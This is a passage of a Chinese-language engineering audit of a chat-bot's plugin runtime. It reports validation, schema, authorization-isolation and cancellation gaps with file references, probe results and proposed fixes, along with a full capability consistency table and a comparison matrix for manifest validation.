- 修复：`contacts.search@1` 的归一化集合改为 `['all','friend','user','group']`，把 `friend` 折成 `all`、其余原样传给 `ContactsCache.search`；或改由 `contacts.list@1` 提供 `contact_lookup` 的筛选（列表已支持 `all/user/group`）。加一条 `type=user` 返回 2 个用户的回归用例。

### C-04（P2，运行探针）运行时 `read()` 不按当前 `appVersion/appEpoch` 校验清单

- `src/services/unifiedPluginRuntime.js:129-141` `validAppCompatibility(manifest)` 只检查 `version`/`minAppVersion`/`maxAppVersion` 的格式、floor 与 epoch 唯一性；不接收当前 `appVersion`/`appEpoch`。`read()`（`:226-278`）调用 `acceptedProviders(manifest)` 后直接继续，不调用 `pluginProtocol.validateAppVersion`。
- `bot.js:163-165` 明明在 `pluginOptions` 里传了 `{appVersion: version, appEpoch: 1}`，但 `UnifiedPluginRuntime` 构造函数（`:209-215`）只解构 `dataDir, logger, enabled, hostCall, maxConcurrent`，这两个字段是死参数。
- 与 `pluginProtocol.js:177-186` 的 `validateAppVersion`（按当前版本/代次判断 `app_version_incompatible`）直接分叉。运行探针（真实 `validateManifest` + 真实 `UnifiedPluginRuntime.read`，临时 root，grant 与 manifest 匹配）：

| 变体（其余同 baseline） | `validateManifest(raw,{appVersion:'4.9.0'})` | `read('probe')` |
|---|---|---|
| baseline（min 4.1.5、无 max、epoch 默认1） | ACCEPT | ACCEPT |
| `minAppVersion:'99.0.0'` | REJECT `app_version_incompatible` | **ACCEPT** |
| `maxAppVersion:'4.2.0'` | REJECT `app_version_incompatible` | **ACCEPT** |
| `appCompatibility:[{appEpoch:2,minAppVersion:'1.0.0'}]`（仅 epoch2） | REJECT `app_version_incompatible` | **ACCEPT** |
| `appCompatibility:[{appEpoch:1,minAppVersion:'4.1.5',maxAppVersion:'4.2.0'}]` | REJECT `app_version_incompatible` | **ACCEPT** |

- 影响：应用从旧版本升级后，已安装但声明 `maxAppVersion` 低于新版本的插件仍被内核判为已安装/已批准并执行；仅声明 epoch 2 的清单也会被 epoch 1 内核接受。实际启动器是否在安装/启用阶段再兜底校验，超出本批范围（见 §5 未核清单），所以定 P2 而非 P1。
- 修复：让 `UnifiedPluginRuntime` 接收并保存 `appVersion`/`appEpoch`，在 `read()` 里调用一个共享的 `validateAppVersion(manifest,{appVersion,appEpoch})`；或者明确文档化「版本/代次只由安装器负责，内核 read 不校验」，同时删掉/改掉 `bot.js` 的死参数以避免误以为已校验。补矩阵测试。

### C-05（P2，系统性）46/63 enabled 能力仍用通用 `json` schema

- 统计（脚本，对当前磁盘 registry）：

```text
enabled = 63
inputSchema == 'json'  : 46
outputSchema == 'json' : 47   （voice.settings@1 是唯一 input 结构化/output json）
input typed: 17  (status.read, search.query, model.complete, pat.ack, features.read, features.control,
                  message.send, message.sendCover, message.sendImage, process.start/status/cancel,
                  voice.settings, message.status, relay.start/status/stop)
output typed: 16
```

- `pluginProtocolRegistry.json:938` 的 `"json": {"type": "json"}` 在 `capabilitySchema.js:20` 只做 `jsonSafe`（`JSON.stringify(value)!==undefined`）；`:63-69` 的 `validate` 因此对对象字段、额外键、长度、枚举全无约束。`invokeHostAdmitted` 的输入校验（`unifiedCapabilityDispatcher.js:719`）与输出校验（`:776`）对这些能力形同虚设。
- 与文档的硬要求对照：`docs/能力契约规范.md:20-21`（inputSchema 必答必填/类型/范围/大小，outputSchema 必答成功/排队/处理中/外部确认）、`:31`（schema 必须由机器可校验定义承载，不能各处维护一套）、`:55`（`inputSchema`/`outputSchema`… 是当前登记字段）、`:137`（新能力「定义严格输入输出 schema 和边界」）。
- 已观察到的直接后果（即使不另立新 ID，都由这层缺失放大）：
  - `contacts.search@1` 的 `type` 无 enum，handler 与调用方词表分叉（C-03）；
  - `message.sendImage.input@1` 虽结构化，却缺少 `url/file` 互斥约束，handler `file` 分支优先并静默忽略同时给的 `url`；schema 只 `required:['chatId']`，输入 `{chatId}` 也能通过准入然后在远端下载步骤才失败；
  - 46 条 handler 的输出无边界：如 `stickers.status@1` 直接返回 `stickerService.status()`（含 `dir`、`configuredDir`、`jobs`、`maintenance` 等内部字段），`settings.read@1` 返回 `configFile`/`dataDir` 本机路径，`moments.result@1` 返回整个 `items`；
  - malformed/非对象输入（数组、字符串）常在多个 json schema handler 里被默认值/`text()` 静默吞掉，而不是以 `invalid_host_capability_input` 拒绝（如 `reminders.list@1` 读不到 `input.limit` 就按 100 返回全部；`contacts.list@1` 对非对象按 `{}` 返回全量，测试已明确把后者当预期）。
- 修复顺序建议：先写高风险（`settings.write`、`reminders.create/cancel`、`moments.request/action/publish/result`、`memory.write`、`persona.write`、`contacts.*`、`message.*`），再只读能力；每条提供 input `required/type/enum/maxLength/additionalProperties:false` 与 output 的公开投影 schema；在 CI 加「没有 `json` schema，除非豁免清单」检查。注意这是兼容性改动：按 `能力契约规范` 的「兼容扩展」原则只增可选字段/收紧明显非法输入，并对旧调用方回归。

### C-06（P3）两套 manifest 校验的规则差异与市场脚本误报

完整规则级矩阵见 §3；运行探针结果已在 C-04 表列出（`minAppVersion 4.1.0`、`maxAppVersion abc`、`version 99999999999999.0.0`、`version 1.0`、`kind:'plugin'`、`dataAccess:[]`、`settingsSchema` 未知关键字）。另外：

```text
manifest = {..., appEpoch: 2, minAppVersion:'1.0.0', ...}
validateManifest(raw, {appVersion:'4.9.0'})            -> REJECT app_version_incompatible   # 默认 appEpoch=1
validateManifest(raw, {appVersion:'4.9.0',appEpoch:2})-> ACCEPT
scripts/verify-market-plugins.js verifyEntry(entry,{appVersion:'4.9.0'})
   -> {"ok":false,"reasons":["app_version_incompatible"]}
```

`scripts/verify-market-plugins.js:43-45` 不解析 manifest 的 `appEpoch`/`appCompatibility` 来传 `appEpoch`，所以所有仅作 epoch 2 声明的插件都会被市场复验报不兼容；同一脚本还把 manifest 先 `JSON.stringify` 再传（重复键/键序已被吃掉，理论上无法发现原始文件的重复键，这是次要事实）。`validateManifest` 的 `parseStrict` 只在直接传原始字节时生效。

### C-07（P3 待确认，M-13 复核）归属隔离

- `reminders.list@1`（`features/reminders.js:14-15`）→ `runtime.reminders.list({limit})` → `reminderService.list`（`reminderService.js:543-548`）只过滤掉 `kind === 'diary' || kind === 'plugin'`，并没有按当前 `plugin` 过滤；因此任何获批 `reminders.list@1` 的插件能看到用户的所有普通提醒和其他插件用 `reminders.create@1` 创建的提醒（`id/chatId/text/dueAt/status`）。
- `reminders.cancel@1`（`:32-38`）签名无 `plugin`，只按 `id` 调 `runtime.reminders.cancel(id)`；`reminderService.cancel`（`:495-505`）不区分来源，`pending/retrying` 的任意提醒（包括其他插件的）可被取消；发送中的返回 409。
- `moments.result@1`（`features/moments.js:83-86`）忽略 `plugin`，直接 `runtime.moments.result(text(body.id,64))`；`MomentsService.result`（`moments.js:748-753`）只校验 `pluginTaskAllowed(j)`（若 job 无 pluginId 直接 true），不校验调用方是不是 job 的创建者。由于 `MomentsService` 只有一个全局 `this.job`，且 id 是随机 UUID（需先知道 id），实际风险取决于 id 是否外泄；但 `reminders.list` 会把 id 直接给出来，不能把「UUID 不可猜」当隔离。
- `message.status@1`（`features/message.js:32-51`）是正面参照：按 `pluginId/pluginHash/pluginEpoch/pluginAuthRevision` 过滤，并且 `confirmed` 只在宿主收到 `confirmed` 时 true。
- 对照规范：`docs/能力契约规范.md:48-61` 只写了异步任务在「领取和执行前重新读取当前授权」，没有写 list/cancel/result 的 owner 语义；`docs/CHANGELOG.md:799` 也只说「表情包与消息队列都记插件归属，撤销授权后未发出的任务会被作废」。因此该差异**需要产品/协议确认**：若定义成全量管理权，应在 registry/文档写明并要求独立 consent；若定义成 owner-only，则应按 `message.status` 的过滤方式修改并把越权用例补齐。`reminders.enqueue@1`（`:60-73`）忽略 `plugin` 也不写归属，未来若开放给插件会直接 fail-open。

### C-08（P3，运行探针）`message.status@1` 的 `finishedAt` 对表情任务用的是创建时间

- 代码：`features/message.js:49-51`：

```js
const finishedAt = item?.finishedAt || ownedSticker?.at || 0;
return { id: input.id, status, confirmed: status === 'done',
  ...(Number.isFinite(finishedAt) && finishedAt > 0 ? { finishedAt: Math.max(0, finishedAt) } : {}) };
```

- `StickerService.add`（`stickerService.js:265`）`at: this.now()` 是创建时刻；`claim/ack/cancelReserved`（`:430-493`）只改 `status/error`，从未设置 `finishedAt`；`job.at` 在取消时甚至被改写为取消时刻（`:438`），不是统一的完成时刻。
- 探针输出见上（queued 与 confirmed 返回相同 `finishedAt:1760000000000`，而 `at` 是创建时间）。对照 `message.send@1` 的提醒任务：`finishedAt` 初始为 0，只有 `ack` 终态才写入（`reminderService.js:466-489`），在排队/发送中不返回该字段（现有测试 `tests/feature-capabilities-message.test.js:151-157` 只断言 `{id,status,confirmed}`，因为 `finishedAt:0` 被省略）。
- 修复：在表情 `ack`、`cancelReserved`、`reconcile` 超时作废（`stickerService.js:216-232,471-493`）时写 `finishedAt: this.now()`；仅 `fn` 终态才返回，或明确改名为 `createdAt` 并调整 schema。加 `at>0` 的用例。

### C-09（P3，静态）`stickers.status@1` 的 `sideEffect:none` 与落盘行为不符

- registry `stickers.status@1`（`pluginProtocolRegistry.json:537-543`）`inputSchema:'json'`、`outputSchema:'json'`、`sideEffect:'none'`、`requiresConsent:false`。
- handler（`features/stickers.js:16-19`）在功能开启时返回 `{status: runtime.stickerService.status()}`；`StickerService.status()`（`stickerService.js:501-528`）先 `requireEnabled()`，再 `this.ensureDiscovered()`（`:507`）；`ensureDiscovered()`（`:604-622`）每 3 秒节流调用 `stickers.syncDiscoveredCategories(this.config, this.root)`（`:610`）；该函数在发现新目录或删除目录时 `writeExtraCategories(config, root, next)`（`adapters/stickers.js:741`）→ `fs.writeFileSync`（`:679`）。
- 因此「只读、无副作用、免 consent」的插件调用会在用户文件目录发生变化后写 `data/sticker-categories.json`。同文件还调用了 `meanings.annotate` 等只读逻辑；写盘只在 discovered 有差异时发生，影响较小，但 registry 的副作用等级会决定 dispatcher 的完成语义/重试治理（`unifiedCapabilityDispatcher.js:14-20,767-775`）以及启动器授权描述，所以记 P3。
- 修复：保持 status 纯读（去掉 `ensureDiscovered` 的写入，把它挪到 `reconcile`/维护任务）；或把 `sideEffect` 改为 `local-write` 并调整 consent 展示。

### C-10（P3，静态）`message.sendImage@1` URL 下载不合作取消/截止

- `features/message.js:109` handler 签名 `async (input, plugin) => {`，没有接收第三参数 `{signal, deadline}`；`:123` 调 `remoteImage.fetchImage(input.url, { fetchImpl: ... })` 未传 `signal`（也未把剩余 deadline 转成 timeoutMs）。而 dispatcher 在 `unifiedCapabilityDispatcher.js:765-766` 确实把 `{signal: inherited.signal, deadline: inherited.deadline}` 作为第三参数传给所有 handler；`remoteImage.fetchImage` 支持 `{signal, timeoutMs}`（`remoteImage.js:70-80`，abort 监听 `:76`，返回前检查 `:100`）。
- 后果：插件调用若在下载期间被调用方 abort 或超过 `deadline`，`unifiedPluginRuntime.js:543-552` 会在 host call 返回后 `this.check(job)` 判 `capability_timeout` 并回给 worker 超时，但宿主 handler 仍在继续下载；下载完成后还可能 `saveImage` 并 `stickerService.enqueueImage` 入队。也就是说调用方收到超时/取消结果，却仍有外部发送任务被排队。`docs/CHANGELOG.md:801-804` 已坦白「运行中的操作仍需合作取消，忽略信号的实现会一直占着名额直到返回，超时或取消也不代表副作用没发生」，因此这是已知设计限制下的实现缺口，不是未披露的回归，定 P3。
- 修复：handler 接收第三参数，把 `signal` 与 `Math.min(10000, deadline-Date.now())` 传给 `fetchImage`，并在 `saveImage`/`enqueueImage` 前再检查取消/截止；和 C-02 一起改。

### 其他观察（不单独定级）

- `relay.status@1` 的 handler（`features/relay.js:6`）调 `relayManager.status(plugin)`，其 `owned()` 用 `pluginCall:'relay.start@1'` 调 `isPluginTaskAuthorized`（`pluginRelayManager.js:61-67`），要求 `plugin.calls` 仍包含 `relay.start@1`；若用户只批准了 `relay.status@1` 或撤销了 `start` 但保留 `status`，`status` 返回 `grant_revoked`，而 `relay.stop@1` 只做 `capturePluginAuthorization` 不检查 `start`（`:248-255`），权限粒度不一致。属边缘授权 UX，待产品确认，未计入 P 级问题。
- `reminders.cancel@1` handler（`features/reminders.js:35-37`）对 `runtime.reminders.cancel` 的所有 `ok:false`（`not found` / `sending` / 已结束）统一抛 `reminder_not_found`；而 HTTP 路由保留 service 原状态（`routes/reminders.js:76-81` 注释说明响应形状兼容）。插件看到的是笼统错误，且 4 级 worker 的 `host.call` 还会把多数错误折叠为 `host_call_failed`（`unifiedPluginRuntime.js:550-551`），错误码区分度有限。
- `message.sendCover@1`/`message.sendImage@1` 当前在 Flutter 启动器里被明确排除默认勾选且 checkbox disabled（`launcher_flutter/lib/ui/pages/plugins_page.dart:1304-1309,1374-1377`；`plugin_market_service.dart:1581-1586`），CHANGELOG `:639` 说这是「独立授权，默认不随普通调用自动批准」；Node 端能力已 enabled，但本批未确认启动器是否有另一条独立授权入口（见 §5 待确认）。

---

## 2. 能力核对总表（63 个 enabled 能力，全量）

> 图例：**一致**＝schema 有字段边界且 handler 读写/输出逐项核对一致；**一致\***＝handler 实际读写与已列调用点/测试一致，但 input/output schema 是通用 `json`（无机器边界，计入 C-05；不能声称「严格 schema 一致」）；**漂移**＝有明确字段/副作用/调用方不一致（括号内结论）；**待确认**＝归属或调用者问题未定。  
> 「input schema 行 / output schema 行」为 `pluginProtocolRegistry.json` 当前行号；同一 `json` schema 定义在 `:938`，`empty-object` 在 `:941`。Handler 行号为首个能力键定义行；「无宿主调用（仅插件）」表示 4 级插件可经 `host.call` 调用、仓库内只有测试直调；`reminders.enqueue@1` 不在 level4 calls，为 host-only 且无生产调用者。`bot.js`/`hostTools.js`/`routes/*` 路径均相对仓库根，未单列 `src/` 前缀时见 §1 引用处的完整路径。

| 能力名 | input schema 行 | output schema 行 | handler 行 | 主要调用点 | 结论 |
|---|---|---|---|---|---|
| `status.read@1` | `empty-object`@941 | `status.summary@1`@1168 | `src/services/features/core.js:21` | `hostTools.js:111` | 一致 |
| `search.query@1` | `search.query.input@1`@1820 | `search.query.output@1`@1869 | `src/services/features/core.js:107` | `chatAgentTools.js:36` | 一致 |
| `model.complete@1` | `model.complete.input@1`@1872 | `model.complete.output@1`@1915 | `src/services/features/core.js:142` | 无宿主调用（仅插件） | 一致（`usage` 可选项未返回） |
| `pat.ack@1` | `pat.ack.input@1`@947 | `pat.ack.output@1`@968 | `src/services/features/pat.js:8` | `routes/pat.js:42` | 一致 |
| `settings.read@1` | `json`@938 | `json`@938 | `src/services/features/core.js:23` | `routes/settings.js:25` | 一致* |
| `features.read@1` | `empty-object`@941 | `features.read.output@1`@1015 | `src/services/features/core.js:25` | 无宿主调用（仅插件） | 一致 |
| `features.control@1` | `features.control.input@1`@984 | `features.control.output@1`@1094 | `src/services/features/core.js:29` | 无宿主调用（仅插件） | 一致 |
| `persona.read@1` | `json`@938 | `json`@938 | `src/services/features/personaSettings.js:39` | 无宿主调用（仅插件） | 一致* |
| `memory.recent@1` | `json`@938 | `json`@938 | `src/services/features/memory.js:31` | 无宿主调用（仅插件） | 一致* |
| `reminders.list@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:14` | `routes/reminders.js:47` | 待确认（C-07） |
| `reminders.create@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:17` | `routes/reminders.js:58`、`bot.js:328` | 一致* |
| `reminders.cancel@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:32` | `bot.js:273,296`（路由取消直调 service `routes/reminders.js:78`） | 待确认（C-07） |
| `stickers.status@1` | `json`@938 | `json`@938 | `src/services/features/stickers.js:16` | 无宿主调用（仅插件） | 漂移（C-09） |
| `diary.status@1` | `json`@938 | `json`@938 | `src/services/features/diary.js:14` | `routes/diary.js:13` | 一致* |
| `moments.latest@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:60` | `hostTools.js:154` | 一致* |
| `care.decide@1` | `json`@938 | `json`@938 | `src/services/features/core.js:43` | `routes/care.js:66` | 一致* |
| `care.context@1` | `json`@938 | `json`@938 | `src/services/features/core.js:66` | 无宿主调用（仅插件） | 一致* |
| `contacts.search@1` | `json`@938 | `json`@938 | `src/services/features/contacts.js:33` | `hostTools.js:83` | 漂移（C-03） |
| `wechat.status@1` | `json`@938 | `json`@938 | `src/services/features/core.js:86` | `hostTools.js:113,226` | 一致* |
| `bridge.status@1` | `json`@938 | `json`@938 | `src/services/features/core.js:92` | 无宿主调用（仅插件） | 一致* |
| `digest.generate@1` | `json`@938 | `json`@938 | `src/services/features/digest.js:13` | `routes/digest.js:36` | 一致* |
| `plugins.status@1` | `json`@938 | `json`@938 | `src/services/features/core.js:98` | `hostTools.js:123` | 一致* |
| `reminders.rules@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:47` | `routes/reminders.js:43` | 一致* |
| `reminders.enqueue@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:60` | **无生产调用者**（host-only，仅测试） | 待确认（无生产调用者） |
| `reminders.due@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:76` | `routes/reminders.js:85` | 一致* |
| `reminders.ack@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:83` | `routes/reminders.js:92` | 一致* |
| `reminders.permission@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:91` | `routes/reminders.js:38` | 一致* |
| `stickers.enqueue@1` | `json`@938 | `json`@938 | `src/services/features/stickers.js:26` | `routes/stickers.js:267` | 一致* |
| `stickers.gate@1` | `json`@938 | `json`@938 | `src/services/features/stickers.js:22` | `routes/stickers.js:61` | 一致* |
| `stickers.pending@1` | `json`@938 | `json`@938 | `src/services/features/stickers.js:34` | `routes/stickers.js:277` | 一致* |
| `stickers.claim@1` | `json`@938 | `json`@938 | `src/services/features/stickers.js:36` | `routes/stickers.js:285` | 一致* |
| `stickers.ack@1` | `json`@938 | `json`@938 | `src/services/features/stickers.js:38` | `routes/stickers.js:305` | 一致* |
| `stickers.cancel@1` | `json`@938 | `json`@938 | `src/services/features/stickers.js:42` | `routes/stickers.js:293` | 一致* |
| `diary.generate@1` | `json`@938 | `json`@938 | `src/services/features/diary.js:19` | `routes/diary.js:18` | 一致* |
| `diary.read@1` | `json`@938 | `json`@938 | `src/services/features/diary.js:26` | `hostTools.js:140` | 一致* |
| `digest.status@1` | `json`@938 | `json`@938 | `src/services/features/digest.js:9` | `routes/digest.js:26,38` | 一致* |
| `moments.snapshot@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:63` | `routes/moments.js:138` | 一致* |
| `moments.request@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:65` | `routes/moments.js:143` | 一致* |
| `moments.action@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:74` | `routes/moments.js:147`、`hostTools.js:230` | 一致* |
| `moments.result@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:83` | `routes/moments.js:151` | 待确认（C-07） |
| `moments.publish@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:110` | `routes/moments.js:111,133` | 一致* |
| `moments.settings@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:88` | `routes/moments.js:56,60,87` | 一致* |
| `moments.claim@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:128` | `routes/moments.js:156,166` | 一致* |
| `moments.complete@1` | `json`@938 | `json`@938 | `src/services/features/moments.js:140` | `routes/moments.js:171` | 一致* |
| `contacts.get@1` | `json`@938 | `json`@938 | `src/services/features/contacts.js:54` | `routes/wechat.js:31` | 一致* |
| `contacts.list@1` | `json`@938 | `json`@938 | `src/services/features/contacts.js:61` | `routes/wechat.js:81` | 一致* |
| `persona.write@1` | `json`@938 | `json`@938 | `src/services/features/personaSettings.js:61` | `routes/persona.js:34` | 一致* |
| `settings.write@1` | `json`@938 | `json`@938 | `src/services/features/personaSettings.js:69` | `routes/settings.js:13` | 漂移（C-01） |
| `memory.recall@1` | `json`@938 | `json`@938 | `src/services/features/memory.js:46` | `hostTools.js:60` | 一致* |
| `memory.write@1` | `json`@938 | `json`@938 | `src/services/features/memory.js:70` | 无宿主调用（仅插件） | 一致* |
| `message.send@1` | `message.send.input@1`@1979 | `message.submit.output@1`@1954 | `src/services/features/message.js:53` | 无宿主调用（仅插件） | 一致 |
| `message.sendCover@1` | `message.sendCover.input@1`@2017 | `message.submit.output@1`@1954 | `src/services/features/message.js:74` | 无宿主调用（仅插件；launcher 默认授权不勾选） | 一致 |
| `message.sendImage@1` | `message.sendImage.input@1`@2049 | `message.submit.output@1`@1954 | `src/services/features/message.js:109` | 无宿主调用（仅插件；launcher 默认授权不勾选） | 漂移（C-02/C-10） |
| `reminders.pendingFor@1` | `json`@938 | `json`@938 | `src/services/features/reminders.js:41` | `bot.js:233` | 一致* |
| `contacts.sync@1` | `json`@938 | `json`@938 | `src/services/features/contacts.js:41` | `routes/wechat.js:111` | 一致* |
| `process.start@1` | `process.start.input@1`@2713 | `process.task.output@1`@2772 | `src/services/features/processes.js:4` | 无宿主调用（仅插件） | 一致 |
| `process.status@1` | `process.task.input@1`@2758 | `process.task.output@1`@2772 | `src/services/features/processes.js:5` | 无宿主调用（仅插件） | 一致 |
| `process.cancel@1` | `process.task.input@1`@2758 | `process.task.output@1`@2772 | `src/services/features/processes.js:6` | 无宿主调用（仅插件） | 一致 |
| `voice.settings@1` | `voice.settings.input@1`@2825 | `json`@938 | `src/services/features/voice.js:5` | `hostTools.js:176` | 待确认（输出 `json`，C-05） |
| `message.status@1` | `message.status.input@1`@2830 | `message.status.output@1`@2844 | `src/services/features/message.js:32` | 无宿主调用（仅插件） | 漂移（C-08） |
| `relay.start@1` | `relay.start.input@1`@2878 | `relay.status.output@1`@2906 | `src/services/features/relay.js:5` | 无宿主调用（仅插件） | 一致 |
| `relay.status@1` | `relay.empty.input@1`@2901 | `relay.status.output@1`@2906 | `src/services/features/relay.js:6` | 无宿主调用（仅插件） | 一致（注①） |
| `relay.stop@1` | `relay.empty.input@1`@2901 | `relay.status.output@1`@2906 | `src/services/features/relay.js:7` | 无宿主调用（仅插件） | 一致 |

注①：字段与 schema 一致；但 handler 经 `owned()` 额外要求 `relay.start@1` 仍在当前批准 calls 中（`pluginRelayManager.js:61-67`），若用户只批准 `relay.status@1` 会得到 `grant_revoked`，见 §1「其他观察」。

### 逐项核对要点（typed schema 的字段级结论）

- **`status.read@1`**：handler `{version:String(runtime.version||''),running:true,pluginProtocol:registry.format}` 与 `status.summary@1` 的 `version(max40)/running/pluginProtocol const whale-plugin/1` 完全匹配；`runtime.version` 为空时仍满足 string。
- **`search.query@1`**：handler 读取 `input.query/freshness/dateRange/timeoutMs/signal/deadline`；输出把 `items` 投影为 `title/url/snippet/publishedAt/fetchedAt/provider`（必填 `title,url,snippet` 均 `text()` 成 string），`attempts` 过滤 `provider/status` 可选 `code/elapsedMs`，`requested` 固定 `query/freshness/dateRange`；与 `chat.search.output@1` 的 `required(text,items,status)`、`additionalProperties:false` 一致。潜在注意点：`publishedAt/fetchedAt` 未按 schema `maxLength:64` 截断，但当前适配器产出为 null 或 ISO 时间串（<64）。
- **`model.complete@1`**：handler 只读 `system/turns/maxTokens`（schema 字段全用），返回 `{text}`（截断 64000）；output schema 的 `usage` 为可选对象但 handler 从不产生（已列入 §4 未用字段）。`system` 可缺省→`''`；`turns` 由 schema 保证结构；`maxTokens` clamp 到 1–32000 与 schema 一致。
- **`pat.ack@1`**：input 必需 `patId/ok`，`ok` schema 为 boolean；route `routes/pat.js:38-42` 先 `Boolean(body.ok)`（`ok=body.ok===true`）再传；handler 返回 `{ok:true,settled:Boolean(...)}`，匹配 `pat.ack.output@1` 的 required `ok,settled`。桥接 `bridge/sender_mixin.py:611-614` 把 `reason` 截到 60 字、`patId` 来自内核，长度在 schema 内。
- **`features.read@1` / `features.control@1`**：`features.list` 的 17 项字段与 `features.read.output@1` 的 `required`/`additionalProperties:false`/枚举 `effect`/长度均吻合（脚本比对 17 项 label/desc 长度：max label 21<120、max desc 140<1200）。`features.control.input@1` 的 9 个 enum key 全部在 REGISTRY 中 `controllable:true`，handler `disable/release` 两分支都能返回 output schema 所需全部字段；`!plugin` 时 `feature_control_forbidden`（该能力无宿主调用，仅插件）。
- **`message.send@1` / `sendCover@1`**：input 字段全部被读取（chatId/text/delivery/name/chatType；sendCover 的 coverId/name/chatType/chatId），`text` 二次清洗 `slice(0,16000)` 并在空时抛 `invalid_host_capability_input`；输出 `{id:slice(0,80),status:'queued',confirmed:false}` 与 `message.submit.output@1` 的 required/const/enum 一致；无 plugin 时 `plugin_required`（与测试一致）。`sendCover` 的 `resolveCoverArtifact` 异常码原样抛或 `cover_artifact_invalid`。
- **`process.start/status/cancel@1`**：handler 直接转 `PluginProcessManager.start/status/cancel`；`view()`（`pluginProcessManager.js:29-33`）返回 schema 所需 7 字段（`taskId,status,pid,startedAt,finishedAt,exitCode,reason`），`status` 枚举都覆盖；`process.start.input@1` 的 `requestKey/command/args/cwd/env/timeoutMs/logFile` 均在 manager 被读取/校验，`env` 经 `pluginEnvironment` 白名单+长度校验。
- **`relay.start/status/stop@1`**：`start` 读取 `bind/port`（schema 要求必填，handler 里的默认值因此只在直调 handler 时用到）；`view()` 返回 `listening/bind/port` 匹配 `relay.status.output@1`；`status/stop` input 为 `empty-object`（`additionalProperties:false`），handler 忽略入参，调用方都传 `{}`。
- **`message.status@1`**：input `id` 1..80；输出枚举映射覆盖 reminder 的 `pending/retrying/retry/sending/done/failed/cancelled/unconfirmed` 与 sticker 的 `queued/reserved/sending/confirmed/failed/cancelled/unconfirmed`；owner 过滤字段与 `capturePluginAuthorization` 一致；`finishedAt` 语义问题见 C-08。
- **`message.sendImage@1`**：input 声明的 `chatId/url/file/name/chatType` 中 `chatType` 未读；`url` 与 `file` 同时给时 file 优先、都缺时通过准入后在下载抛错（缺 anyOf）；其余输出形状符合 `message.submit.output@1`。

---

## 3. manifest 两套校验规则差异矩阵（M-11 深挖）

对象 A：`pluginProtocol.validateManifest(raw,{appVersion,appEpoch,entryBytes})`（`src/services/pluginProtocol.js:365-375`，市场复验脚本/测试/作者侧使用）。  
对象 B：`UnifiedPluginRuntime.read(id)` / `acceptedProviders(manifest)`（`src/services/unifiedPluginRuntime.js:164-186,226-278`，内核加载实际使用）。  
「实测」均用临时插件目录 + 匹配 grant，让 A/B 面对同一 manifest 字节（除特别说明）：

| 规则 | A `validateManifest`（pluginProtocol.js） | B `acceptedProviders/read`（unifiedPluginRuntime.js） | 等价性与实测 |
|---|---|---|---|
| 原始字节解析 | `parseStrict` `:18-84`：UTF-8 fatal、拒重复键、`__proto__` 作为数据定义 | `JSON.parse(decoder.decode(rawManifest))` `:239-240`；仅 manifest 含 `agentTools`/声明 agent provider 时在 `:243-245` 用 `parseStrict(rawManifest)` 再校验 | **不等价**：无 agentTools 时重复键 read 取后者覆盖；A 拒 `manifest_duplicate_key:name`。已用临时目录探针实测（同一份含重复 `"name"` 的原始 manifest + 匹配 grant）：A 拒 / B 收 |
| 顶层 unknown / required | `:191`（allowed 列表）、`:193`（required 列表） | `:165-166` 同一 `registry.manifest` 列表 | 等价 |
| `kind` 字段 | 显式 `if (own(manifest,'kind')) throw manifest_kind_unsupported` `:192`；且 `manifest.kind` 不在 required | `registry.manifest.allowed` 包含 `kind`（`pluginProtocolRegistry.json` manifest.allowed 第 21 项），acceptedProviders 只按 allowed 检查，**未拒绝 kind** | **不等价**：`kind:'plugin'` 实测 A 拒 `manifest_kind_unsupported` / B **接受** |
| 版本格式/范围 | `compareVersion` `:86-98`：`^\d+(?:\.\d+){2,3}$`（至少 3 段），按数值比较，不限制段值上限 | `versionParts` `:108-112`：`^\d+(?:\.\d+){1,3}$`（允许 2 段），每段 ≤2147483647；`validRange` `:122-127`、`validAppCompatibility` `:129-141` | **不等价**：`version:'1.0'` A 拒 `manifest_version_invalid` / B 收；`version:'99999999999999.0.0'` A 收 / B 拒 |
| 当前 `appVersion` 兼容性 | `validateAppVersion` `:177-186`：按 `appVersion/appEpoch` 判 `minAppVersion/maxAppVersion/appCompatibility`，不兼容抛 `app_version_incompatible` | `read()` 无当前版本/代次输入；`validAppCompatibility` 只做结构/floor/唯一性；`UnifiedPluginRuntime` 构造函数 `:209-215` 不使用 `appVersion/appEpoch`（`bot.js:164-165` 传入的是死参数） | **不等价**：`minAppVersion:'99.0.0'`、`maxAppVersion:'4.2.0'`、仅 epoch2 range、过期 epoch1 range 均 A 拒 / B 收 |
| 当前 `appEpoch` 匹配 | `validateAppVersion` `:177-186`：无 `appCompatibility` 时要求 `(manifest.appEpoch??1) === appEpoch`；有 range 时要求存在对应 epoch 且版本命中 | `validAppCompatibility` `:129-141` 只校验每个 range 的 epoch ∈ {1,2}、floor、唯一性；不校验当前 epoch | **不等价**：`appCompatibility:[{appEpoch:2,minAppVersion:'1.0.0'}]` 在默认 `appEpoch:1` 下 A 拒 / B 收 |
| `minAppVersion` 下限（floor） | `validateCommonMetadata` `:150-175` 不检查下限；只要 `appVersion >= minAppVersion` 即可 | `validRange(range, floor)` `:122-127,139`：epoch1 要求 ≥ `[4,1,2]`，epoch2 要求 ≥ `[1,0,0]` | **不等价（B 更严）**：`minAppVersion:'4.1.0'`（默认 epoch1）A 收 / B 拒 |
| `maxAppVersion` 格式与倒挂 | `:160` `compareVersion(manifest.maxAppVersion, manifest.minAppVersion) < 0`；`compareVersion` 对非法字符串返回 null，`null < 0` 为 false，**漏拒**；`validateAppVersion` 同样把 null 比较吃掉 | `validRange`: `maximum=versionParts(...)`；`maxAppVersion !== undefined && !== '' && maximum && versionAtLeast(maximum,minimum)`，非法格式 maximum=null → false | **不等价（A 漏拒）**：`maxAppVersion:'abc'` A 收 / B 拒 |
